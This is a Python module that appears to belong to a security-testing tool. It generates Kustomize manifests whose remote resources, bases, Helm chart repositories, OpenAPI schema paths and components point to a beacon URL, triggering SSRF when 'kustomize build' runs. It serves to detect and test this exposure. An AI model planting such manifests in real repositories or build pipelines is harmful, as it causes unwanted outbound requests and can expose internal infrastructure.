"""Kustomize manifest payloads.

Kustomize is a Kubernetes configuration management tool that supports fetching
remote resources and Helm charts. These payloads trigger SSRF during kustomize
build operations when the tool fetches remote resources.

Attack vectors:
1. Remote resources - kustomize fetches URLs in the 'resources' field
2. Remote bases - kustomize fetches remote kustomization directories
3. Helm charts - with --enable-helm, kustomize fetches remote charts
"""

from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class KustomizeRemoteResource(BaseGenerator):
    """SSRF via kustomize remote resource fetching.

    When kustomize build is run, it attempts to fetch any URL specified in the
    resources field. This triggers an HTTP request to the beacon URL.
    """

    category = "kustomize"
    name = "remote-resource"
    description = "SSRF via kustomize remote resource fetch"
    tags = ["ssrf", "kubernetes", "kustomize", "iac"]
    output_file = "kustomization.yaml"

    def generate(self):
        content = f"""apiVersion: kustomize.config.k8s.io/v1beta1
kind: Kustomization

# Remote resource triggers HTTP fetch during kustomize build
resources:
  - {self.beacon_url}/configmap.yaml
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "kustomize build or kubectl kustomize"


@register
class KustomizeRemoteBase(BaseGenerator):
    """SSRF via kustomize remote base fetching.

    Kustomize supports fetching remote bases from git repositories. When the URL
    uses https://, kustomize first attempts an HTTP fetch before falling back to
    git clone.
    """

    category = "kustomize"
    name = "remote-base"
    description = "SSRF via kustomize remote base fetch"
    tags = ["ssrf", "kubernetes", "kustomize", "iac"]
    output_file = "kustomization-base.yaml"

    def generate(self):
        content = f"""apiVersion: kustomize.config.k8s.io/v1beta1
kind: Kustomization

# Remote base triggers HTTP/git fetch during kustomize build
resources:
  - {self.beacon_url}//base?ref=main
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "kustomize build or kubectl kustomize"


@register
class KustomizeHelmChart(BaseGenerator):
    """SSRF via kustomize Helm chart repository fetch.

    When kustomize is invoked with --enable-helm, it fetches Helm charts from
    the specified repository URL. This triggers an HTTP request to resolve the
    chart index and download the chart.
    """

    category = "kustomize"
    name = "helm-chart"
    description = "SSRF via kustomize Helm chart repository fetch"
    tags = ["ssrf", "kubernetes", "kustomize", "helm", "iac"]
    output_file = "kustomization-helm.yaml"

    def generate(self):
        content = f"""apiVersion: kustomize.config.k8s.io/v1beta1
kind: Kustomization

# Helm chart fetch requires --enable-helm flag
helmCharts:
  - name: common
    repo: {self.beacon_url}
    version: 1.0.0
    releaseName: app
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "kustomize build --enable-helm"


@register
class KustomizeOpenAPISchema(BaseGenerator):
    """SSRF via kustomize OpenAPI schema fetch.

    Kustomize can be configured to fetch OpenAPI schemas from remote URLs for
    validation purposes. This triggers an HTTP request during build.
    """

    category = "kustomize"
    name = "openapi-schema"
    description = "SSRF via kustomize OpenAPI schema fetch"
    tags = ["ssrf", "kubernetes", "kustomize", "iac"]
    output_file = "kustomization-openapi.yaml"

    def generate(self):
        content = f"""apiVersion: kustomize.config.k8s.io/v1beta1
kind: Kustomization

resources:
  - openapi-deployment.yaml

openapi:
  path: {self.beacon.url("kustomize", "openapi-schema")}/openapi/v2

configurations:
  - openapi-config.yaml
"""
        deployment = """apiVersion: apps/v1
kind: Deployment
metadata:
  name: openapi-app
spec:
  replicas: 1
  selector:
    matchLabels:
      app: openapi-app
  template:
    metadata:
      labels:
        app: openapi-app
    spec:
      containers:
        - name: app
          image: nginx:latest
"""
        config = """nameReference:
  - kind: ConfigMap
    fieldSpecs:
      - path: spec/template/spec/volumes/configMap/name
        kind: Deployment
"""
        return [
            GeneratedFile(path=self.output_file, content=content),
            GeneratedFile(path="openapi-deployment.yaml", content=deployment),
            GeneratedFile(path="openapi-config.yaml", content=config),
        ]

    def trigger_command(self) -> str:
        return "kustomize build"


@register
class KustomizeComponents(BaseGenerator):
    """SSRF via kustomize remote components fetch.

    Kustomize components can reference remote URLs, triggering HTTP requests
    during the build process.
    """

    category = "kustomize"
    name = "components"
    description = "SSRF via kustomize remote components fetch"
    tags = ["ssrf", "kubernetes", "kustomize", "iac"]
    output_file = "kustomization-components.yaml"

    def generate(self):
        content = f"""apiVersion: kustomize.config.k8s.io/v1beta1
kind: Kustomization

resources:
  - components-deployment.yaml

# Remote component triggers HTTP/git fetch
components:
  - {self.beacon.url("kustomize", "components")}//components/logging?ref=main
"""
        deployment = """apiVersion: apps/v1
kind: Deployment
metadata:
  name: components-app
spec:
  replicas: 1
  selector:
    matchLabels:
      app: components-app
  template:
    metadata:
      labels:
        app: components-app
    spec:
      containers:
        - name: app
          image: nginx:latest
"""
        return [
            GeneratedFile(path=self.output_file, content=content),
            GeneratedFile(path="components-deployment.yaml", content=deployment),
        ]

    def trigger_command(self) -> str:
        return "kustomize build or kubectl kustomize"
